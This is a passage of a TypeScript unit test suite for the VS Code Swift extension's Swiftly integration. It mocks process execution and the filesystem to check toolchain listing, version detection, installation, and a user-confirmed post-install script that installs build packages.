//===----------------------------------------------------------------------===//
//
// This source file is part of the VS Code Swift open source project
//
// Copyright (c) 2025 the VS Code Swift project authors
// Licensed under Apache License v2.0
//
// See LICENSE.txt for license information
// See CONTRIBUTORS.txt for the list of VS Code Swift project authors
//
// SPDX-License-Identifier: Apache-2.0
//
//===----------------------------------------------------------------------===//
import { expect } from "chai";
import * as fs from "fs/promises";
import * as os from "os";
import { match } from "sinon";
import * as vscode from "vscode";

import * as askpass from "@src/askpass/askpass-server";
import { handleMissingSwiftly, promptForSwiftlyInstallation } from "@src/commands/installSwiftly";
import { installSwiftlyToolchainWithProgress } from "@src/commands/installSwiftlyToolchain";
import { SwiftLogger } from "@src/logging/SwiftLogger";
import {
    Swiftly,
    handleMissingSwiftlyToolchain,
    parseSwiftlyMissingToolchainError,
} from "@src/toolchain/swiftly";
import * as filesystem from "@src/utilities/filesystem";
import * as utilities from "@src/utilities/utilities";
import { ExecFileError } from "@src/utilities/utilities";

import {
    MockedObject,
    instance,
    mockFn,
    mockGlobalFunction,
    mockGlobalModule,
    mockGlobalObject,
    mockGlobalValue,
    mockObject,
} from "../../MockUtils";

import mockFS = require("mock-fs");

suite("Swiftly Unit Tests", () => {
    const mockAskpass = mockGlobalModule(askpass);
    const mockUtilities = mockGlobalModule(utilities);
    const mockedPlatform = mockGlobalValue(process, "platform");
    const mockedEnv = mockGlobalValue(process, "env");
    const mockOS = mockGlobalModule(os);
    const mockedFetch = mockGlobalValue(globalThis, "fetch");

    setup(() => {
        mockAskpass.withAskpassServer.callsFake(task => task("nonce", 8080));
        mockUtilities.execFile.reset();
        mockUtilities.execFileStreamOutput.reset();
        mockOS.tmpdir.reset();
        mockedFetch.setValue(async () => ({}) as Response);

        // Mock os.tmpdir() to return a valid temp directory path for Windows compatibility
        mockOS.tmpdir.returns(process.platform === "win32" ? "C:\\temp" : "/tmp");

        mockedPlatform.setValue("darwin");
        mockedEnv.setValue({});
        mockFS({});
    });

    teardown(() => {
        mockFS.restore();
    });

    suite("use()", () => {
        test("sets the global toolchain if no cwd is provided", async () => {
            // Mock version check to return 1.0.1
            mockUtilities.execFile.withArgs("swiftly", ["--version"]).resolves({
                stdout: "1.1.0\n",
                stderr: "",
            });
            // "swiftly use" succeeds
            mockUtilities.execFile.withArgs("swiftly", match.array.startsWith(["use"])).resolves();

            await Swiftly.use("6.1.0");

            expect(mockUtilities.execFile).to.have.been.calledWith("swiftly", [
                "use",
                "-y",
                "--global-default",
                "6.1.0",
            ]);
        });

        test("sets the toolchain in cwd if it is provided", async () => {
            // CWD exists
            mockFS({ "/home/user/project": mockFS.directory() });
            // Mock version check to return 1.0.1
            mockUtilities.execFile.withArgs("swiftly", ["--version"]).resolves({
                stdout: "1.1.0\n",
                stderr: "",
            });
            // "swiftly use" succeeds
            mockUtilities.execFile.withArgs("swiftly", match.array.startsWith(["use"])).resolves();

            await Swiftly.use("6.1.0", "/home/user/project");

            expect(mockUtilities.execFile).to.have.been.calledWith(
                "swiftly",
                ["use", "-y", "6.1.0"],
                match.has("cwd", "/home/user/project")
            );
            const stats = await fs.stat("/home/user/project/.swift-version");
            expect(stats.isFile(), "Expected .swift-version file to be created").to.be.true;
        });
    });

    suite("inUseVersion()", () => {
        let mockLogger: SwiftLogger;

        setup(() => {
            mockLogger = instance(
                mockObject<SwiftLogger>({ trace: mockFn(), debug: mockFn(), error: mockFn() })
            );
            // Mock version check to return 1.1.1
            mockUtilities.execFile.withArgs("swiftly", ["--version"]).resolves({
                stdout: "1.1.1\n",
                stderr: "",
            });
        });

        test("returns the version of the active toolchain as reported by swiftly", async () => {
            mockUtilities.execFile.withArgs("swiftly", ["use", "--format=json"]).resolves({
                stdout: '{ "source" : { "globalDefault" : {} }, "version" : "6.3.2" }',
                stderr: "",
            });
            expect(await Swiftly.inUseVersion("swiftly", mockLogger)).to.equal("6.3.2");
            expect(mockLogger.error).to.not.have.been.called;
        });

        test("returns undefined if swiftly reports no toolchain version", async () => {
            mockUtilities.execFile.withArgs("swiftly", ["use", "--format=json"]).resolves({
                stdout: '{ "source" : { "globalDefault" : {} } }',
                stderr: "",
            });
            expect(await Swiftly.inUseVersion("swiftly", mockLogger)).to.be.undefined;
            expect(mockLogger.error).to.not.have.been.called;
        });

        test("returns undefined if swiftly gives empty output", async () => {
            mockUtilities.execFile.withArgs("swiftly", ["use", "--format=json"]).resolves({
                stdout: " ",
                stderr: "",
            });
            expect(await Swiftly.inUseVersion("swiftly", mockLogger)).to.be.undefined;
            expect(mockLogger.error).to.not.have.been.called;
        });

        test("returns undefined and logs an error if swiftly reports malformed JSON", async () => {
            mockUtilities.execFile.withArgs("swiftly", ["use", "--format=json"]).resolves({
                stdout: "{",
                stderr: "",
            });
            expect(await Swiftly.inUseVersion("swiftly", mockLogger)).to.be.undefined;
            expect(mockLogger.error).to.have.been.calledOnce;
        });
    });

    suite("globalInUseVersion()", () => {
        let mockLogger: SwiftLogger;

        setup(() => {
            mockLogger = instance(mockObject<SwiftLogger>({ error: mockFn() }));
            mockedEnv.setValue({ SWIFTLY_HOME_DIR: "/test/swiftly" });
        });

        test("reads the global toolchain from the swiftly config without running swiftly", async () => {
            mockFS({
                "/test/swiftly/config.json": JSON.stringify({
                    inUse: "6.2.3",
                    installedToolchains: ["6.2.3"],
                }),
            });

            expect(await Swiftly.globalInUseVersion(mockLogger)).to.equal("6.2.3");
            expect(mockUtilities.execFile).to.not.have.been.called;
        });

        test("falls back to the default swiftly home directory", async () => {
            mockedEnv.setValue({});
            mockedPlatform.setValue("darwin");
            mockOS.homedir.returns("/Users/test");
            mockFS({
                "/Users/test/.swiftly/config.json": JSON.stringify({ inUse: "6.3" }),
            });

            expect(await Swiftly.globalInUseVersion(mockLogger)).to.equal("6.3");
        });

        test("returns undefined if no global toolchain is in use", async () => {
            mockFS({ "/test/swiftly/config.json": JSON.stringify({ installedToolchains: [] }) });

            expect(await Swiftly.globalInUseVersion(mockLogger)).to.be.undefined;
            expect(mockLogger.error).to.not.have.been.called;
        });

        test("returns undefined if the global toolchain is malformed", async () => {
            mockFS({ "/test/swiftly/config.json": JSON.stringify({ inUse: 6 }) });

            expect(await Swiftly.globalInUseVersion(mockLogger)).to.be.undefined;
            expect(mockLogger.error).to.not.have.been.called;
        });

        test("returns undefined if swiftly is not installed", async () => {
            expect(await Swiftly.globalInUseVersion(mockLogger)).to.be.undefined;
            expect(mockLogger.error).to.not.have.been.called;
        });

        test("returns undefined and logs an error if the config is malformed", async () => {
            mockFS({ "/test/swiftly/config.json": "{" });

            expect(await Swiftly.globalInUseVersion(mockLogger)).to.be.undefined;
            expect(mockLogger.error).to.have.been.calledOnce;
        });
    });

    suite("list()", () => {
        test("should return toolchain names and locations from list command for version 1.1.0", async () => {
            // Mock version check to return 1.1.0
            mockUtilities.execFile.withArgs("swiftly", ["--version"]).resolves({
                stdout: "1.1.0\n",
                stderr: "",
            });

            // Mock list command with JSON output
            mockUtilities.execFile.withArgs("swiftly", ["list", "--format=json"]).resolves({
                stdout: JSON.stringify({
                    toolchains: [
                        {
                            inUse: true,
                            isDefault: true,
                            location: "/home/.swiftly/toolchains/swift-5.9.0-RELEASE",
                            version: {
                                major: 5,
                                minor: 9,
                                patch: 0,
                                name: "swift-5.9.0-RELEASE",
                                type: "stable",
                            },
                        },
                        {
                            inUse: true,
                            isDefault: true,
                            location: "/home/.swiftly/toolchains/swift-5.10.0-RELEASE",
                            version: {
                                major: 5,
                                minor: 10,
                                patch: 0,
                                name: "swift-5.10.0-RELEASE",
                                type: "stable",
                            },
                        },
                        {
                            inUse: true,
                            isDefault: true,
                            location: "/home/.swiftly/toolchains/swift-5.10.1-RELEASE",
                            version: {
                                major: 5,
                                minor: 10,
                                patch: 1,
                                name: "swift-5.10.1-RELEASE",
                                type: "stable",
                            },
                        },
                        {
                            inUse: false,
                            isDefault: false,
                            version: {
                                name: "xcode",
                                type: "system",
                            },
                        },
                        {
                            inUse: false,
                            isDefault: false,
                            location:
                                "/home/.swiftly/toolchains/swift-DEVELOPMENT-SNAPSHOT-2021-10-15-a",
                            version: {
                                major: 5,
                                minor: 10,
                                branch: "development",
                                date: "2021-10-15",
                                name: "swift-DEVELOPMENT-SNAPSHOT-2021-10-15-a",
                                type: "snapshot",
                            },
                        },
                        {
                            inUse: false,
                            isDefault: false,
                            location:
                                "/home/.swiftly/toolchains/swift-DEVELOPMENT-SNAPSHOT-2023-10-15-a",
                            version: {
                                major: 5,
                                minor: 10,
                                branch: "development",
                                date: "2023-10-15",
                                name: "swift-DEVELOPMENT-SNAPSHOT-2023-10-15-a",
                                type: "snapshot",
                            },
                        },
                        {
                            inUse: false,
                            isDefault: false,
                            location: "/home/.swiftly/toolchains/swift-5.8.0-RELEASE",
                            version: {
                                major: 5,
                                minor: 8,
                                patch: 0,
                                name: "swift-5.8.0-RELEASE",
                                type: "stable",
                            },
                        },
                    ],
                }),
                stderr: "",
            });

            const result = await Swiftly.list();

            // Toolchains should be sorted newest to oldest with system toolchains appearing first, followed by
            // stable toolchains, and finally snapshot toolchains.
            expect(result).to.deep.equal([
                { name: "xcode", location: undefined },
                {
                    name: "swift-5.10.1-RELEASE",
                    location: "/home/.swiftly/toolchains/swift-5.10.1-RELEASE",
                },
                {
                    name: "swift-5.10.0-RELEASE",
                    location: "/home/.swiftly/toolchains/swift-5.10.0-RELEASE",
                },
                {
                    name: "swift-5.9.0-RELEASE",
                    location: "/home/.swiftly/toolchains/swift-5.9.0-RELEASE",
                },
                {
                    name: "swift-5.8.0-RELEASE",
                    location: "/home/.swiftly/toolchains/swift-5.8.0-RELEASE",
                },
                {
                    name: "swift-DEVELOPMENT-SNAPSHOT-2023-10-15-a",
                    location: "/home/.swiftly/toolchains/swift-DEVELOPMENT-SNAPSHOT-2023-10-15-a",
                },
                {
                    name: "swift-DEVELOPMENT-SNAPSHOT-2021-10-15-a",
                    location: "/home/.swiftly/toolchains/swift-DEVELOPMENT-SNAPSHOT-2021-10-15-a",
                },
            ]);

            expect(mockUtilities.execFile).to.have.been.calledWith("swiftly", ["--version"]);
            expect(mockUtilities.execFile).to.have.been.calledWith("swiftly", [
                "list",
                "--format=json",
            ]);
        });

        test("should be able to parse future additions to the output and ignore unexpected types", async () => {
            // Mock version check to return 1.1.0
            mockUtilities.execFile.withArgs("swiftly", ["--version"]).resolves({
                stdout: "1.1.0\n",
                stderr: "",
            });
            // Mock list command with JSON output
            mockUtilities.execFile.withArgs("swiftly", ["list", "--format=json"]).resolves({
                stdout: JSON.stringify({
                    toolchains: [
                        {
                            inUse: false,
                            isDefault: false,
                            version: {
                                name: "xcode",
                                type: "system",
                                newProp: 1, // Try adding a new property.
                            },
                            newProp: 1, // Try adding a new property.
                        },
                        {
                            inUse: false,
                            isDefault: false,
                            version: {
                                // Try adding an unexpected version type.
                                type: "something_else",
                            },
                            newProp: 1, // Try adding a new property.
                        },
                        {
                            inUse: true,
                            isDefault: true,
                            location: "/home/.swiftly/toolchains/swift-5.9.0-RELEASE",
                            version: {
                                major: 5,
                                minor: 9,
                                patch: 0,
                                name: "swift-5.9.0-RELEASE",
                                type: "stable",
                                newProp: 1, // Try adding a new property.
                            },
                            newProp: 1, // Try adding a new property.
                        },
                        {
                            inUse: false,
                            isDefault: false,
                            location: "/home/.swiftly/toolchains/swift-5.8.0-RELEASE",
                            version: {
                                major: 5,
                                minor: 8,
                                patch: 0,
                                name: "swift-5.8.0-RELEASE",
                                type: "stable",
                                newProp: 1, // Try adding a new property.
                            },
                            newProp: "", // Try adding a new property.
                        },
                        {
                            inUse: false,
                            isDefault: false,
                            location:
                                "/home/.swiftly/toolchains/swift-DEVELOPMENT-SNAPSHOT-2023-10-15-a",
                            version: {
                                major: 5,
                                minor: 10,
                                branch: "development",
                                date: "2023-10-15",
                                name: "swift-DEVELOPMENT-SNAPSHOT-2023-10-15-a",
                                type: "snapshot",
                                newProp: 1, // Try adding a new property.
                            },
                            newProp: 1, // Try adding a new property.
                        },
                    ],
                }),
                stderr: "",
            });

            const result = await Swiftly.list();

            expect(result).to.deep.equal([
                { name: "xcode", location: undefined },
                {
                    name: "swift-5.9.0-RELEASE",
                    location: "/home/.swiftly/toolchains/swift-5.9.0-RELEASE",
                },
                {
                    name: "swift-5.8.0-RELEASE",
                    location: "/home/.swiftly/toolchains/swift-5.8.0-RELEASE",
                },
                {
                    name: "swift-DEVELOPMENT-SNAPSHOT-2023-10-15-a",
                    location: "/home/.swiftly/toolchains/swift-DEVELOPMENT-SNAPSHOT-2023-10-15-a",
                },
            ]);

            expect(mockUtilities.execFile).to.have.been.calledWith("swiftly", ["--version"]);
            expect(mockUtilities.execFile).to.have.been.calledWith("swiftly", [
                "list",
                "--format=json",
            ]);
        });

        test("should return toolchain names from the configuration file for version 1.0.1", async () => {
            // Mock version check to return 1.0.1
            mockUtilities.execFile.withArgs("swiftly", ["--version"]).resolves({
                stdout: "1.0.1\n",
                stderr: "",
            });

            // Swiftly home directory contains a config.json
            mockedEnv.setValue({ SWIFTLY_HOME_DIR: "/home/.swiftly" });
            mockFS({
                "/home/.swiftly/config.json": JSON.stringify({
                    installedToolchains: ["swift-5.9.0", "swift-6.0.0"],
                }),
            });

            const result = await Swiftly.list();

            // Toolchains should be sorted by name in descending order
            expect(result).to.deep.equal([{ name: "swift-6.0.0" }, { name: "swift-5.9.0" }]);
        });

        test("should return empty array when the configuration file has malformed toolchains", async () => {
            mockUtilities.execFile.withArgs("swiftly", ["--version"]).resolves({
                stdout: "1.0.1\n",
                stderr: "",
            });
            mockedEnv.setValue({ SWIFTLY_HOME_DIR: "/home/.swiftly" });
            mockFS({
                "/home/.swiftly/config.json": JSON.stringify({ installedToolchains: "6.0.0" }),
            });

            expect(await Swiftly.list()).to.deep.equal([]);
        });

        test("should return empty array when platform is not supported", async () => {
            mockedPlatform.setValue("win32");

            const result = await Swiftly.list();

            expect(result).to.deep.equal([]);
            expect(mockUtilities.execFile).not.have.been.called;
        });

        test("should warn and return empty array when version is null", async () => {
            mockedPlatform.setValue("darwin");
            const mockLogger = {
                info: () => {},
                error: () => {},
                warn: () => {},
                debug: () => {},
                trace: () => {},
            };

            // Mock version to return undefined (not installed)
            mockUtilities.execFile
                .withArgs("swiftly", ["--version"])
                .rejects(new Error("Command not found"));

            const result = await Swiftly.list(mockLogger as any);

            expect(result).to.deep.equal([]);
            expect(mockUtilities.execFile).to.have.been.calledWith("swiftly", ["--version"]);
        });

        test("list should handle errors and return empty array", async () => {
            mockedPlatform.setValue("darwin");
            const mockLogger = {
                info: () => {},
                error: () => {},
                warn: () => {},
                debug: () => {},
                trace: () => {},
            };

            mockUtilities.execFile.withArgs("swiftly", ["--version"]).rejects(new Error("error"));

            const result = await Swiftly.list(instance(mockLogger));

            expect(result).to.deep.equal([]);
        });

        test("getToolchainInstallLegacy should return empty array when installedToolchains is not an array", async () => {
            mockedPlatform.setValue("darwin");
            mockedEnv.setValue({ SWIFTLY_HOME_DIR: "/test/swiftly" });

            // Mock getConfig to return invalid installedToolchains
            const mockConfig = {
                installedToolchains: "not-an-array",
            };

            mockFS.restore();
            mockFS({
                "/test/swiftly/config.json": JSON.stringify(mockConfig),
            });

            const result = await (Swiftly as any).listFromSwiftlyConfig();

            expect(result).to.deep.equal([]);
        });
    });

    suite("version", () => {
        test("should return undefined on unsupported platform", async () => {
            mockedPlatform.setValue("win32");

            const result = await Swiftly.version();

            expect(result).to.be.undefined;
            expect(mockUtilities.execFile).to.not.have.been.called;
        });

        test("should handle execFile errors", async () => {
            mockedPlatform.setValue("darwin");
            const mockLogger = {
                info: () => {},
                error: () => {},
                warn: () => {},
                debug: () => {},
                trace: () => {},
            };

            mockUtilities.execFile
                .withArgs("swiftly", ["--version"])
                .rejects(new Error("Command not found"));

            const result = await Swiftly.version(mockLogger as any);

            expect(result).to.be.undefined;
            expect(mockUtilities.execFile).to.have.been.calledWith("swiftly", ["--version"]);
        });
    });

    suite("supportsJsonOutput", () => {
        test("should return false on unsupported platform", async () => {
            mockedPlatform.setValue("win32");

            const result = await (Swiftly as any).supportsJsonOutput();

            expect(result).to.be.false;
            expect(mockUtilities.execFile).to.not.have.been.called;
        });

        test("should handle execFile errors and log them", async () => {
            mockedPlatform.setValue("darwin");
            const mockLogger = {
                info: () => {},
                error: () => {},
                warn: () => {},
                debug: () => {},
                trace: () => {},
            };

            mockUtilities.execFile
                .withArgs("swiftly", ["--version"])
                .rejects(new Error("Command failed"));

            const result = await (Swiftly as any).supportsJsonOutput(mockLogger);

            expect(result).to.be.false;
            expect(mockUtilities.execFile).to.have.been.calledWith("swiftly", ["--version"]);
        });
    });

    suite("installToolchain", () => {
        test("should throw error on unsupported platform", async () => {
            mockedPlatform.setValue("win32");

            await expect(
                Swiftly.installToolchain("6.0.0", "/path/to/extension")
            ).to.eventually.be.rejectedWith("Swiftly is not supported on this platform");
            expect(mockUtilities.execFile).to.not.have.been.called;
        });

        test("should install toolchain successfully on macOS without progress callback", async () => {
            mockedPlatform.setValue("darwin");
            mockUtilities.execFileStreamOutput.withArgs("swiftly").resolves();

            const tmpDir = os.tmpdir();
            mockFS({
                [tmpDir]: {},
            });

            await Swiftly.installToolchain("6.0.0", "/path/to/extension");

            expect(mockUtilities.execFileStreamOutput).to.have.been.calledWith(
                "swiftly",
                ["install", "6.0.0", "--assume-yes", "--post-install-file", match.string],
                match.any,
                match.any,
                match.any,
                match.any
            );
        });

        test("should attempt to install toolchain with progress callback on macOS", async () => {
            mockedPlatform.setValue("darwin");
            const progressCallback = () => {};

            mockUtilities.execFile.withArgs("mkfifo").resolves({ stdout: "", stderr: "" });
            mockUtilities.execFileStreamOutput.withArgs("swiftly", match.array).resolves();
            os.tmpdir();
            mockFS({});

            // This test verifies the method starts the installation process
            // The actual file stream handling is complex to mock properly
            try {
                await Swiftly.installToolchain("6.0.0", "/path/to/extension", progressCallback);
            } catch (error) {
                // Expected due to mock-fs limitations with named pipes
                expect((error as Error).message).to.include("ENOENT");
            }

            expect(mockUtilities.execFile).to.have.been.calledWith("mkfifo", match.array);
        });

        test("should handle installation error properly", async () => {
            mockedPlatform.setValue("darwin");
            const installError = new Error("Installation failed");
            mockUtilities.execFileStreamOutput.withArgs("swiftly").rejects(installError);

            const tmpDir = os.tmpdir();
            mockFS({
                [tmpDir]: {},
            });

            await expect(
                Swiftly.installToolchain("6.0.0", "/path/to/extension")
            ).to.eventually.be.rejectedWith("Installation failed");
        });
    });

    suite("listAvailable()", () => {
        test("should return empty array on unsupported platform", async () => {
            mockedPlatform.setValue("win32");

            const result = await Swiftly.listAvailable();

            expect(result).to.deep.equal([]);
        });

        test("should return empty array when Swiftly is not installed", async () => {
            mockedPlatform.setValue("darwin");
            mockUtilities.execFile
                .withArgs("swiftly", ["--version"])
                .rejects(new Error("Command not found"));

            const result = await Swiftly.listAvailable();

            expect(result).to.deep.equal([]);
        });

        test("should return empty array when Swiftly version doesn't support JSON output", async () => {
            mockedPlatform.setValue("darwin");
            mockUtilities.execFile.withArgs("swiftly", ["--version"]).resolves({
                stdout: "1.0.0\n",
                stderr: "",
            });

            const result = await Swiftly.listAvailable();

            expect(result).to.deep.equal([]);
        });

        test("should return available toolchains with installation status", async () => {
            mockedPlatform.setValue("darwin");
            mockUtilities.execFile.withArgs("swiftly", ["--version"]).resolves({
                stdout: "1.1.0\n",
                stderr: "",
            });
            mockUtilities.execFile
                .withArgs("swiftly", ["list-available", "--format=json"])
                .resolves({
                    stdout: JSON.stringify({
                        toolchains: [
                            {
                                inUse: false,
                                installed: false,
                                isDefault: false,
                                version: {
                                    type: "stable",
                                    major: 6,
                                    minor: 0,
                                    patch: 0,
                                    name: "6.0.0",
                                },
                            },
                            {
                                inUse: false,
                                installed: true,
                                isDefault: false,
                                version: {
                                    type: "system",
                                    name: "xcode",
                                },
                            },
                            {
                                inUse: false,
                                installed: false,
                                isDefault: false,
                                version: {
                                    type: "stable",
                                    major: 6,
                                    minor: 0,
                                    patch: 1,
                                    name: "6.0.1",
                                },
                            },
                            {
                                inUse: false,
                                installed: false,
                                isDefault: false,
                                version: {
                                    type: "snapshot",
                                    major: 6,
                                    minor: 1,
                                    branch: "main",
                                    date: "2025-01-15",
                                    name: "main-snapshot-2025-01-15",
                                },
                            },
                            {
                                inUse: false,
                                installed: false,
                                isDefault: false,
                                version: {
                                    type: "stable",
                                    major: 5,
                                    minor: 9,
                                    patch: 0,
                                    name: "5.9.0",
                                },
                            },
                            {
                                inUse: false,
                                installed: false,
                                isDefault: false,
                                version: {
                                    type: "snapshot",
                                    major: 5,
                                    minor: 9,
                                    branch: "main",
                                    date: "2023-01-15",
                                    name: "main-snapshot-2023-01-15",
                                },
                            },
                            {
                                inUse: false,
                                installed: false,
                                isDefault: false,
                                version: {
                                    type: "stable",
                                    major: 5,
                                    minor: 10,
                                    patch: 0,
                                    name: "5.10.0",
                                },
                            },
                            {
                                inUse: false,
                                installed: false,
                                isDefault: false,
                                version: {
                                    type: "stable",
                                    major: 5,
                                    minor: 10,
                                    patch: 1,
                                    name: "5.10.1",
                                },
                            },
                        ],
                    }),
                    stderr: "",
                });

            const result = await Swiftly.listAvailable();

            // Toolchains should be sorted newest to oldest with system toolchains appearing first, followed by
            // stable toolchains, and finally snapshot toolchains.
            expect(result.map(toolchain => toolchain.version.name)).to.deep.equal([
                "xcode",
                "6.0.1",
                "6.0.0",
                "5.10.1",
                "5.10.0",
                "5.9.0",
                "main-snapshot-2025-01-15",
                "main-snapshot-2023-01-15",
            ]);
        });

        test("should be able to parse future additions to the output and ignore unexpected types", async () => {
            mockedPlatform.setValue("darwin");
            mockUtilities.execFile.withArgs("swiftly", ["--version"]).resolves({
                stdout: "1.1.0\n",
                stderr: "",
            });
            mockUtilities.execFile
                .withArgs("swiftly", ["list-available", "--format=json"])
                .resolves({
                    stdout: JSON.stringify({
                        toolchains: [
                            {
                                inUse: false,
                                installed: false,
                                isDefault: false,
                                version: {
                                    // Try adding an unexpected version type.
                                    type: "something_else",
                                },
                                newProp: 1, // Try adding a new property.
                            },
                            {
                                inUse: false,
                                installed: false,
                                isDefault: false,
                                version: {
                                    type: "stable",
                                    major: 6,
                                    minor: 0,
                                    patch: 0,
                                    name: "6.0.0",
                                    newProp: 1, // Try adding a new property.
                                },
                                newProp: 1, // Try adding a new property.
                            },
                            {
                                inUse: false,
                                installed: false,
                                isDefault: false,
                                version: {
                                    type: "snapshot",
                                    major: 6,
                                    minor: 1,
                                    branch: "main",
                                    date: "2025-01-15",
                                    name: "main-snapshot-2025-01-15",
                                    newProp: 1, // Try adding a new property.
                                },
                                newProp: 1, // Try adding a new property.
                            },
                        ],
                    }),
                    stderr: "",
                });

            const result = await Swiftly.listAvailable();
            expect(result).to.deep.equal([
                {
                    inUse: false,
                    installed: false,
                    isDefault: false,
                    version: {
                        type: "stable",
                        major: 6,
                        minor: 0,
                        patch: 0,
                        name: "6.0.0",
                    },
                },
                {
                    inUse: false,
                    installed: false,
                    isDefault: false,
                    version: {
                        type: "snapshot",
                        major: 6,
                        minor: 1,
                        branch: "main",
                        date: "2025-01-15",
                        name: "main-snapshot-2025-01-15",
                    },
                },
            ]);
        });

        test("should handle errors when fetching available toolchains", async () => {
            mockedPlatform.setValue("darwin");
            mockUtilities.execFile.withArgs("swiftly", ["--version"]).resolves({
                stdout: "1.1.0\n",
                stderr: "",
            });
            mockUtilities.execFile
                .withArgs("swiftly", ["list-available", "--format=json"])
                .rejects(new Error("Network error"));
            const result = await Swiftly.listAvailable();
            expect(result).to.deep.equal([]);
        });

        test("should handle snapshot toolchains without major/minor fields", async () => {
            mockedPlatform.setValue("darwin");

            mockUtilities.execFile.withArgs("swiftly", ["--version"]).resolves({
                stdout: "1.1.0\n",
                stderr: "",
            });

            const snapshotResponse = {
                toolchains: [
                    {
                        inUse: false,
                        installed: false,
                        isDefault: false,
                        version: {
                            type: "snapshot",
                            branch: "main",
                            date: "2025-08-26",
                            name: "main-snapshot-2025-08-26",
                        },
                    },
                    {
                        inUse: false,
                        installed: true,
                        isDefault: false,
                        version: {
                            type: "snapshot",
                            branch: "main",
                            date: "2025-08-25",
                            name: "main-snapshot-2025-08-25",
                        },
                    },
                ],
            };

            mockUtilities.execFile
                .withArgs("swiftly", ["list-available", "--format=json", "main-snapshot"])
                .resolves({
                    stdout: JSON.stringify(snapshotResponse),
                    stderr: "",
                });

            const result = await Swiftly.listAvailable("main-snapshot");
            expect(result).to.deep.equal([
                {
                    inUse: false,
                    installed: false,
                    isDefault: false,
                    version: {
                        type: "snapshot",
                        branch: "main",
                        date: "2025-08-26",
                        name: "main-snapshot-2025-08-26",
                    },
                },
                {
                    inUse: false,
                    installed: true,
                    isDefault: false,
                    version: {
                        type: "snapshot",
                        branch: "main",
                        date: "2025-08-25",
                        name: "main-snapshot-2025-08-25",
                    },
                },
            ]);
        });
    });

    suite("Post-Install", () => {
        setup(() => {
            mockedPlatform.setValue("linux");
        });

        test("should call installToolchain with correct parameters", async () => {
            mockUtilities.execFileStreamOutput.withArgs("swiftly").resolves();
            mockUtilities.execFile.withArgs("mkfifo").resolves({ stdout: "", stderr: "" });

            await Swiftly.installToolchain("6.0.0", "/path/to/extension");

            // Verify swiftly install was called with post-install file argument
            expect(mockUtilities.execFileStreamOutput).to.have.been.calledWith(
                "swiftly",
                ["install", "6.0.0", "--assume-yes", "--post-install-file", match.string],
                match.any,
                match.any,
                match.any,
                match.any
            );
        });

        test("should handle swiftly installation errors", async () => {
            const installError = new Error("Swiftly installation failed");
            mockUtilities.execFileStreamOutput.withArgs("swiftly").rejects(installError);
            mockUtilities.execFile.withArgs("mkfifo").resolves({ stdout: "", stderr: "" });

            await expect(
                Swiftly.installToolchain("6.0.0", "/path/to/extension")
            ).to.eventually.be.rejectedWith("Swiftly installation failed");
        });

        test("should handle mkfifo creation errors", async () => {
            const mkfifoError = new Error("Cannot create named pipe");
            mockUtilities.execFile.withArgs("mkfifo").rejects(mkfifoError);

            const progressCallback = () => {};

            await expect(
                Swiftly.installToolchain("6.0.0", "/path/to/extension", progressCallback)
            ).to.eventually.be.rejectedWith("Cannot create named pipe");
        });

        test("should install without progress callback successfully", async () => {
            mockUtilities.execFileStreamOutput.withArgs("swiftly").resolves();

            await Swiftly.installToolchain("6.0.0", "/path/to/extension");

            expect(mockUtilities.execFileStreamOutput).to.have.been.calledWith(
                "swiftly",
                match.array,
                match.any,
                match.any,
                match.any,
                match.any
            );
            // mkfifo should not be called when no progress callback is provided
            expect(mockUtilities.execFile).to.not.have.been.calledWith("mkfifo", match.array);
        });

        test("should create progress pipe when progress callback is provided", async () => {
            mockUtilities.execFileStreamOutput.withArgs("swiftly").resolves();
            mockUtilities.execFile.withArgs("mkfifo").resolves({ stdout: "", stderr: "" });

            const progressCallback = () => {};

            try {
                await Swiftly.installToolchain("6.0.0", "/path/to/extension", progressCallback);
            } catch (error) {
                // Expected due to mock-fs limitations with named pipes in this test environment
            }

            expect(mockUtilities.execFile).to.have.been.calledWith("mkfifo", match.array);
            expect(mockUtilities.execFileStreamOutput).to.have.been.calledWith(
                "swiftly",
                match.array,
                match.any,
                match.any,
                match.any,
                match.any
            );
        });
    });

    suite("Post-Install File Handling", () => {
        const mockVscodeWindow = mockGlobalObject(vscode, "window");

        setup(() => {
            mockedPlatform.setValue("linux");
            mockVscodeWindow.showWarningMessage.reset();
            mockVscodeWindow.showInformationMessage.reset();
            mockVscodeWindow.showErrorMessage.reset();
            mockVscodeWindow.createOutputChannel.reset();

            // Mock createOutputChannel to return a basic output channel mock
            mockVscodeWindow.createOutputChannel.returns({
                show: () => {},
                appendLine: () => {},
                append: () => {},
                hide: () => {},
                dispose: () => {},
                name: "test-channel",
                replace: () => {},
                clear: () => {},
            } as any);
        });

        test("should execute post-install script when user confirms and script is valid", async () => {
            const validScript = `#!/bin/bash
apt-get -y install build-essential
apt-get -y install libncurses5-dev`;

            mockUtilities.execFileStreamOutput
                .withArgs("swiftly", [
                    "install",
                    "6.0.0",
                    "--assume-yes",
                    "--post-install-file",
                    match.string,
                ])
                .callsFake(async (_command, args) => {
                    const postInstallPath = args[4];
                    await fs.writeFile(postInstallPath, validScript);
                });
            mockUtilities.execFile
                .withArgs("chmod", match.array)
                .resolves({ stdout: "", stderr: "" });

            // Mock execFileStreamOutput for sudo
            mockUtilities.execFileStreamOutput.withArgs("sudo").resolves();

            // @ts-expect-error mocking vscode window methods makes type checking difficult
            mockVscodeWindow.showWarningMessage.resolves("Install");

            await Swiftly.installToolchain("6.0.0", "/path/to/extension");

            expect(mockUtilities.execFileStreamOutput).to.have.been.calledWith(
                "swiftly",
                match.array,
                match.any,
                match.any,
                match.any,
                match.any
            );
            expect(mockVscodeWindow.showWarningMessage).to.have.been.calledWith(
                match("Install System Packages")
            );
            expect(mockUtilities.execFile).to.have.been.calledWith("chmod", match.array);
            expect(mockUtilities.execFileStreamOutput).to.have.been.calledWith(
                "sudo",
                match.array,
                match.any,
                match.any,
                null,
                match.object
            );
            expect(mockVscodeWindow.showInformationMessage).to.have.been.calledWith(
                match("Swift 6.0.0 post-install script executed successfully")
            );
        });

        test("should display the install commands inline in the confirmation dialog", async () => {
            const validScript = `#!/bin/bash
apt-get -y install build-essential
apt-get -y install libncurses5-dev`;

            mockUtilities.execFileStreamOutput
                .withArgs("swiftly", [
                    "install",
                    "6.0.0",
                    "--assume-yes",
                    "--post-install-file",
                    match.string,
                ])
                .callsFake(async (_command, args) => {
                    const postInstallPath = args[4];
                    await fs.writeFile(postInstallPath, validScript);
                });

            // @ts-expect-error mocking vscode window methods makes type checking difficult
            mockVscodeWindow.showWarningMessage.resolves("Cancel");

            await Swiftly.installToolchain("6.0.0", "/path/to/extension");

